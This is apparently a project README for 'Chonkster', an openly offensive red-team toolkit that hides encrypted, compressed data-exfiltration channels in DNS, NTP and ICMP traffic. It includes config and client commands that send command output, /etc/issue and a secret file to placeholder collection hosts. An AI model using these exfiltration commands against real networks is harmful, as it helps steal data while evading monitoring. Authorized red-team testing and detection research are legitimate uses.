# Chonkster

![Chonkster Logo](https://placehold.co/600x200?text=Chonkster)

**Chonkster** is a modular exfiltration toolkit that hides data channels in DNS, NTP, and ICMP protocols—fully encrypted, optionally compressed, and easily extensible. Perfect for red teams, security researchers, or anyone wanting to sneak data through standard network traffic.

---

## 🚀 Features

- **Multi-Protocol**: DNS, NTP, ICMP handlers all in one suite
- **AES-GCM Encryption**: End-to-end encryption with optional key per protocol (falls back to a master key)
- **Optional Compression**: Zlib compression to reduce payload size
- **Helpers**: Auto-generate OS-specific download/upload stubs for DNS
- **Pluggable Architecture**: Add new protocol handlers by dropping in a new `protocols/*.py`
- **Rolling Log Files**: Logs captured in `logs/current.log`, auto-rotate at 1 MB (keep 000–999)
- **Debug Mode**: Enable verbose per-packet tracing in the config

---

## 📦 Installation

1. **Clone the repo**
   ```bash
   git clone https://github.com/yourusername/chonkster.git
   cd chonkster
   ```
2. **Install dependencies**
   ```bash
   pip install -r requirements.txt
   ```
3. **Run**
   ```bash
   python3 chonkster.py -c config.yaml
   ```

---

## ⚙️ Configuration (`config.yaml`)

```yaml
dns:
  enabled: true
  ip:      0.0.0.0
  port:    53
  domain:  exfil.example.com
  file:    /path/to/file
  encrypt: true
  key:     # leave blank to auto-generate
  compress: false
  helpers: true
  debug:   false

ntp:
  enabled: true
  ip:      0.0.0.0
  port:    123
  decrypt: true
  key:     # fallback to DNS key if empty
  decompress: false

icmp:
  enabled: true
  ip:      0.0.0.0
  decrypt: true
  key:     # fallback to DNS key
  decompress: false
  debug:   false

http:
  enabled: false
https:
  enabled: false
```

---

## 📖 Usage Examples

### Start the server suite

```bash
python3 chonkster.py -c config.yaml
# Logs will appear both in console and in logs/current.log
```

### DNS exfil client

```bash
python3 dns_client.py --domain exfil.example.com   --key yourkeyhex -c "id" --compress
```

### NTP upload client

```bash
python3 ntp_client.py -s 192.0.2.10 -f /etc/issue   --encrypt --key yourkeyhex --compress
```

### ICMP exfil client

```bash
sudo python3 icmp_client.py -d 192.0.2.10 -f secret.dat   --encrypt --key yourkeyhex --compress
```

---

## 📂 Output

All harvested payloads land in `loot/` with names like:

- `dns.<session>.<timestamp>.bin`
- `ntp.<session>.<timestamp>.bin`
- `icmp.<session>.<timestamp>.bin`

---

## 🤝 Contributing

1. Fork it  
2. Create your feature branch (`git checkout -b feature/fooProtocol`)  
3. Commit your changes (`git commit -m 'Add foo protocol handler'`)  
4. Push to the branch (`git push origin feature/fooProtocol`)  
5. Open a Pull Request  

---

## 🔐 Disclaimer

This tool is intended for authorized security testing and research. Unauthorized use may be illegal. Use responsibly.

---

© 2025 Chonkster Project. All rights reserved.
